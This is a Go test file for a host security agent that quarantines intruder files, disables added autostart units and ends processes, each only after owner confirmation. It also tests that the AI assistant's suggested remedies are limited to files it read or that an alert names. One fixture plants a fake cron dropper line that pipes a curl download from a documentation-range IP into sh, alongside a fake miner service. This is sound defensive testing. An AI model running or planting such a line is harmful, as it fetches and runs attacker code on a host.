package hostagent

import (
	"context"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

// remedyAgent is the lookup host with a root helper that records requests.
func remedyAgent(t *testing.T) (*Agent, *fakeServices) {
	t.Helper()
	a, _ := lookupAgent(t)
	services := &fakeServices{available: true}
	a.mu.Lock()
	a.services = services
	root := a.sensorRoot
	a.mu.Unlock()
	for name, body := range map[string]string{
		"etc/systemd/system/miner.service":    "[Service]\nExecStart=/tmp/blob.bin\n",
		"etc/systemd/system/packaged.service": "[Service]\nExecStart=/usr/bin/ls\n",
		"etc/cron.d/dropper":                  "* * * * * root curl -s http://198.51.100.9/x | sh\n",
		"srv/app/config.php":                  "<?php\n",
	} {
		full := filepath.Join(root, filepath.FromSlash(name))
		_ = os.MkdirAll(filepath.Dir(full), 0755)
		if err := os.WriteFile(full, []byte(body), 0644); err != nil {
			t.Fatal(err)
		}
	}
	list := filepath.Join(root, "var", "lib", "dpkg", "info", "coreutils.list")
	_ = os.WriteFile(list, []byte("/.\n/usr/bin\n/usr/bin/ls\n/etc/systemd/system/packaged.service\n/srv/app/config.php\n"), 0644)
	return a, services
}

func revisionOf(a *Agent) uint64 {
	a.mu.Lock()
	defer a.mu.Unlock()
	return a.revision
}

// previewed is the request as the console sends it once the owner confirms.
func previewed(a *Agent, r ActionRequest) ActionRequest {
	r.Confirmed, r.PreviewToken = true, a.PreviewAction(r).PreviewToken
	return r
}

func TestOnlyAnIntrudersFilesCanBeQuarantined(t *testing.T) {
	for p, allowed := range map[string]bool{
		"/tmp/helper_selftest.py": true, "/var/tmp/x": true, "/dev/shm/x": true, "/dev/sda": false, "/home/devuser/run.sh": true, "/var/www/html/shell.php": true, "/opt/app/bin/tool": true, "/root/.cache/x": true,
		"/etc/cron.d/dropper": true, "/etc/cron.daily/x": true, "/etc/systemd/system/miner.service": true, "/etc/systemd/system/miner.timer": true,
		"/etc/passwd": false, "/etc/ssh/sshd_config": false, "/etc/systemd/system/multi-user.target.wants/miner.service": false, "/etc/systemd/system/notes.txt": false, "/etc/cron.d/sub/x": false,
		"/usr/bin/ls": false, "/bin/sh": false, "/lib/x86_64-linux-gnu/libc.so.6": false, "/boot/vmlinuz": false, "/var/lib/mysql/ibdata1": false, "/var/log/auth.log": false, "/run/x.pid": false,
		"/home/devuser/.ssh/authorized_keys": false, "/root/.ssh/config": false, "/etc/donghuang/host.json": false, "/usr/local/bin/donghuang-host": false,
	} {
		if (quarantineRefusal(p) == "") != allowed {
			t.Errorf("%s: allowed=%v, refusal=%q", p, !allowed, quarantineRefusal(p))
		}
	}
}

func TestOwnerQuarantinesAFileAndPutsItBack(t *testing.T) {
	a, services := remedyAgent(t)
	request := ActionRequest{Kind: "quarantine_file", Path: "/tmp/helper_selftest.py", Reason: "AI 判断是后门", AlertID: "al"}
	preview := a.PreviewAction(request)
	if !preview.Allowed || preview.Source != "/tmp/helper_selftest.py" || len(preview.Details) != 2 || !strings.Contains(preview.Details[1], "SHA-256") || len(preview.Warnings) != 2 {
		t.Fatalf("%+v", preview)
	}
	if _, err := a.PerformAction(context.Background(), request, preview.Revision, nil); err == nil {
		t.Fatal("an unconfirmed remedy must be refused")
	}
	request.Confirmed = true
	if _, err := a.PerformAction(context.Background(), request, preview.Revision, nil); err == nil || !strings.Contains(err.Error(), "重新预览") {
		t.Fatalf("a confirmation that names no preview must be refused: %v", err)
	}
	request.PreviewToken = preview.PreviewToken
	if _, err := a.PerformAction(context.Background(), request, preview.Revision+3, nil); !errors.Is(err, ErrHostConfigConflict) {
		t.Fatalf("a stale revision must be refused: %v", err)
	}
	// What is confirmed is the content that was shown.
	script := filepath.Join(a.sensorRoot, "tmp", "helper_selftest.py")
	shown, _ := os.ReadFile(script)
	if err := os.WriteFile(script, append([]byte("# swapped\n"), shown...), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := a.PerformAction(context.Background(), request, preview.Revision, nil); err == nil || !strings.Contains(err.Error(), "重新预览") || len(services.requests) != 0 {
		t.Fatalf("a file that changed after the preview must be previewed again: %v", err)
	}
	if err := os.WriteFile(script, shown, 0o644); err != nil {
		t.Fatal(err)
	}
	receipt, err := a.PerformAction(context.Background(), request, preview.Revision, nil)
	if err != nil || receipt.Status != "applied" || receipt.Kind != "quarantine_file" || receipt.Source != "/tmp/helper_selftest.py" || !strings.Contains(receipt.Detail, "隔离区") {
		t.Fatalf("%v %+v", err, receipt)
	}
	sent := services.requests[len(services.requests)-1]
	if sent["action"] != "quarantine" || sent["path"] != "/tmp/helper_selftest.py" || len(sent["sha256"].(string)) != 64 || sent["id"] != receipt.ID {
		t.Fatalf("the helper gets the path, the previewed fingerprint and the request id: %+v", sent)
	}
	listed := a.Summary()["remedies"].(map[string]any)
	files := listed["quarantined"].([]QuarantinedFile)
	if listed["available"] != true || len(files) != 1 || files[0].ID != receipt.ID || files[0].Reason != "AI 判断是后门" || files[0].SHA256 != sent["sha256"] {
		t.Fatalf("%+v", listed)
	}

	back := previewed(a, ActionRequest{Kind: "restore_file", QuarantineID: receipt.ID})
	if preview = a.PreviewAction(back); !preview.Allowed || preview.Source != "/tmp/helper_selftest.py" {
		t.Fatalf("%+v", preview)
	}
	if _, err = a.PerformAction(context.Background(), back, preview.Revision, nil); err != nil {
		t.Fatal(err)
	}
	sent = services.requests[len(services.requests)-1]
	if sent["action"] != "restore" || sent["quarantine_id"] != receipt.ID {
		t.Fatalf("%+v", sent)
	}
	if left := a.Summary()["remedies"].(map[string]any)["quarantined"].([]QuarantinedFile); len(left) != 0 {
		t.Fatalf("%+v", left)
	}
	if preview = a.PreviewAction(back); preview.Allowed {
		t.Fatal("a file that went back cannot be restored twice")
	}

	// The helper's refusal is the outcome, and nothing is recorded as held.
	services.fail = errors.New("文件内容在预览之后变了，请重新预览")
	receipt, err = a.PerformAction(context.Background(), request, revisionOf(a), nil)
	if err == nil || receipt.Status != "failed" || !strings.Contains(receipt.Detail, "预览之后变了") {
		t.Fatalf("%v %+v", err, receipt)
	}
	if left := a.Summary()["remedies"].(map[string]any)["quarantined"].([]QuarantinedFile); len(left) != 0 {
		t.Fatalf("%+v", left)
	}
}

func TestRemediesRefuseWhatWouldBreakTheServer(t *testing.T) {
	a, services := remedyAgent(t)
	for name, tc := range map[string]struct {
		request ActionRequest
		says    string
	}{
		"system file":           {ActionRequest{Kind: "quarantine_file", Path: "/usr/bin/ls"}, "系统、软件包或数据目录"},
		"account database":      {ActionRequest{Kind: "quarantine_file", Path: "/etc/passwd"}, "/etc 里只能隔离"},
		"file of a package":     {ActionRequest{Kind: "quarantine_file", Path: "/srv/app/config.php"}, "属于软件包 coreutils"},
		"login keys":            {ActionRequest{Kind: "quarantine_file", Path: "/home/devuser/.ssh/authorized_keys"}, "锁在外面"},
		"gone":                  {ActionRequest{Kind: "quarantine_file", Path: "/tmp/gone"}, "已经不存在"},
		"a directory":           {ActionRequest{Kind: "quarantine_file", Path: "/tmp"}, "只能隔离普通文件"},
		"relative":              {ActionRequest{Kind: "quarantine_file", Path: "tmp/x"}, "完整路径"},
		"unknown quarantine id": {ActionRequest{Kind: "restore_file", QuarantineID: "nope"}, "隔离区里没有"},
		"no process":            {ActionRequest{Kind: "kill_process"}, "需要指定一个进程"},
		"key service":           {ActionRequest{Kind: "disable_unit", Unit: "ssh.service"}, "关键服务"},
		"key service by timer":  {ActionRequest{Kind: "disable_unit", Unit: "systemd-tmpfiles-clean.timer"}, "关键服务"},
		"vendor unit":           {ActionRequest{Kind: "disable_unit", Unit: "nginx.service"}, "不是后来添加的自启项"},
		"unit of a package":     {ActionRequest{Kind: "disable_unit", Unit: "packaged.service"}, "属于软件包 coreutils"},
		"not a unit":            {ActionRequest{Kind: "disable_unit", Unit: "../../etc/passwd"}, "服务或定时器的名字"},
		"never disabled by us":  {ActionRequest{Kind: "enable_unit", Unit: "miner.service"}, "不是由东皇钟禁用的"},
	} {
		if preview := a.PreviewAction(tc.request); preview.Allowed || !strings.Contains(preview.Reason, tc.says) {
			t.Errorf("%s: %+v", name, preview)
		}
		tc.request.Confirmed = true
		if _, err := a.PerformAction(context.Background(), tc.request, revisionOf(a), nil); err == nil {
			t.Errorf("%s: performed", name)
		}
	}
	if len(services.requests) != 0 {
		t.Fatalf("a refused remedy never reaches the helper: %+v", services.requests)
	}

	services.old = true
	if preview := a.PreviewAction(ActionRequest{Kind: "quarantine_file", Path: "/tmp/helper_selftest.py"}); preview.Allowed || !strings.Contains(preview.Reason, "旧版本") {
		t.Fatalf("a helper from an older package is named as the reason: %+v", preview)
	}
	a.mu.Lock()
	a.services = nil
	a.mu.Unlock()
	if preview := a.PreviewAction(ActionRequest{Kind: "kill_process", PID: 4242}); preview.Allowed || !strings.Contains(preview.Reason, "还没有安装") {
		t.Fatalf("%+v", preview)
	}
}

func TestOwnerDisablesAnAddedAutostartEntryAndRestoresIt(t *testing.T) {
	a, services := remedyAgent(t)
	request := previewed(a, ActionRequest{Kind: "disable_unit", Unit: "miner", Reason: "挖矿程序的自启项"})
	preview := a.PreviewAction(request)
	if !preview.Allowed || preview.Source != "miner.service" || !strings.Contains(preview.Details[0], "/etc/systemd/system/miner.service") {
		t.Fatalf("%+v", preview)
	}
	receipt, err := a.PerformAction(context.Background(), request, preview.Revision, nil)
	if err != nil || receipt.Source != "miner.service" {
		t.Fatalf("%v %+v", err, receipt)
	}
	if sent := services.requests[0]; sent["action"] != "disable" || sent["unit"] != "miner.service" {
		t.Fatalf("%+v", sent)
	}
	units := a.Summary()["remedies"].(map[string]any)["disabled_units"].([]DisabledUnit)
	if len(units) != 1 || units[0].Unit != "miner.service" || units[0].Reason != "挖矿程序的自启项" {
		t.Fatalf("%+v", units)
	}
	if preview = a.PreviewAction(request); preview.Allowed || !strings.Contains(preview.Reason, "已经被禁用") {
		t.Fatalf("%+v", preview)
	}
	back := previewed(a, ActionRequest{Kind: "enable_unit", Unit: "miner.service"})
	if _, err = a.PerformAction(context.Background(), back, revisionOf(a), nil); err != nil {
		t.Fatal(err)
	}
	if sent := services.requests[1]; sent["action"] != "enable" || sent["unit"] != "miner.service" {
		t.Fatalf("%+v", sent)
	}
	if units = a.Summary()["remedies"].(map[string]any)["disabled_units"].([]DisabledUnit); len(units) != 0 {
		t.Fatalf("%+v", units)
	}
}

func TestOwnerEndsAProcessPinnedToItsIdentity(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("needs /proc")
	}
	a, services := remedyAgent(t)
	a.mu.Lock()
	a.sensorRoot = "/"
	a.mu.Unlock()
	child := exec.Command("sleep", "60")
	if err := child.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { _ = child.Process.Kill(); _ = child.Wait() }()
	time.Sleep(100 * time.Millisecond)
	request := previewed(a, ActionRequest{Kind: "kill_process", PID: child.Process.Pid})
	preview := a.PreviewAction(request)
	if !preview.Allowed || !strings.Contains(preview.Source, "sleep") || !strings.Contains(strings.Join(preview.Details, " "), "sleep 60") {
		t.Fatalf("%+v", preview)
	}
	if _, err := a.PerformAction(context.Background(), request, preview.Revision, nil); err != nil {
		t.Fatal(err)
	}
	sent := services.requests[0]
	if sent["action"] != "kill" || sent["pid"] != child.Process.Pid || sent["start_ticks"] == "" || !strings.HasSuffix(sent["exe"].(string), "/sleep") {
		t.Fatalf("the helper gets the start time and program to tell a reused PID apart: %+v", sent)
	}
	if preview = a.PreviewAction(ActionRequest{Kind: "kill_process", PID: os.Getpid()}); preview.Allowed || !strings.Contains(preview.Reason, "东皇钟自己") {
		t.Fatalf("%+v", preview)
	}
	if preview = a.PreviewAction(ActionRequest{Kind: "kill_process", PID: 1 << 30}); preview.Allowed || !strings.Contains(preview.Reason, "不在运行") {
		t.Fatalf("%+v", preview)
	}
}

func TestAssistantProposesRemediesOnlyForWhatItSawOrTheAlertNames(t *testing.T) {
	c, model, _ := chatSetup(t, map[string]any{"title": "后门脚本", "analysis": "脚本向外连接并读取文件，判断为后门。", "suggestions": []map[string]any{
		{"title": "隔离脚本", "detail": "移入隔离区", "action": map[string]string{"kind": "quarantine_file", "target": "/tmp/helper_selftest.py"}},
		{"title": "隔离账号库", "detail": "", "action": map[string]string{"kind": "quarantine_file", "target": "/etc/passwd"}},
		{"title": "隔离没看过的文件", "detail": "", "action": map[string]string{"kind": "quarantine_file", "target": "/tmp/other.sh"}},
		{"title": "禁用自启项", "detail": "", "action": map[string]string{"kind": "disable_unit", "target": "miner.service"}},
		{"title": "结束进程", "detail": "", "action": map[string]string{"kind": "kill_process", "target": "PID 1"}},
	}})
	root := c.a.sensorRoot
	for name, body := range map[string]string{"tmp/helper_selftest.py": selftest, "tmp/other.sh": "#!/bin/sh\n", "etc/systemd/system/miner.service": "[Service]\nExecStart=/tmp/x\n"} {
		full := filepath.Join(root, filepath.FromSlash(name))
		_ = os.MkdirAll(filepath.Dir(full), 0755)
		_ = os.WriteFile(full, []byte(body), 0644)
	}
	_ = os.MkdirAll(filepath.Join(root, "var", "lib", "dpkg", "info"), 0755)
	_ = os.WriteFile(filepath.Join(root, "var", "lib", "dpkg", "info", "base.list"), []byte("/.\n"), 0644)
	c.a.mu.Lock()
	c.a.services = &fakeServices{available: true}
	c.a.state.Events = append(c.a.state.Events, Event{ID: "ev-unit", Kind: "persistence_new", Time: time.Now().UTC(), Path: "/etc/systemd/system/miner.service", Summary: "新增自启项"})
	for i := range c.a.state.Alerts {
		c.a.state.Alerts[i].Evidence = append(c.a.state.Alerts[i].Evidence, "ev-unit")
	}
	c.a.mu.Unlock()
	model.script = []string{`{"investigate":[{"tool":"read_file","path":"/tmp/helper_selftest.py"},{"tool":"read_file","path":"/etc/passwd"}]}`}
	_, conv := c.call("POST", "/api/v1/conversations", `{"kind":"alert","id":"al-1"}`)
	conv = c.settled(conv["id"].(string))

	model.mu.Lock()
	first, second := model.inputs[0], model.inputs[1]
	model.mu.Unlock()
	if !strings.Contains(first, `"disable_unit"`) || !strings.Contains(first, "miner.service") || strings.Contains(first, `"quarantine_file"`) {
		t.Fatalf("before looking, only what the alert names is offered: %s", first)
	}
	if !strings.Contains(second, `"quarantine_file"`) || !strings.Contains(second, `"targets":["/tmp/helper_selftest.py"]`) {
		t.Fatalf("a file the model read becomes a target; /etc/passwd never does: %s", second)
	}
	msgs := conv["messages"].([]any)
	suggestions := msgs[len(msgs)-1].(map[string]any)["suggestions"].([]any)
	actions := map[string]any{}
	for _, raw := range suggestions {
		s := raw.(map[string]any)
		actions[s["title"].(string)] = s["action"]
	}
	file, _ := actions["隔离脚本"].(map[string]any)
	unit, _ := actions["禁用自启项"].(map[string]any)
	if file["kind"] != "quarantine_file" || file["path"] != "/tmp/helper_selftest.py" || unit["kind"] != "disable_unit" || unit["unit"] != "miner.service" {
		t.Fatalf("%+v", actions)
	}
	if actions["隔离账号库"] != nil || actions["隔离没看过的文件"] != nil || actions["结束进程"] != nil {
		t.Fatalf("a target that was never offered is advice only: %+v", actions)
	}
}
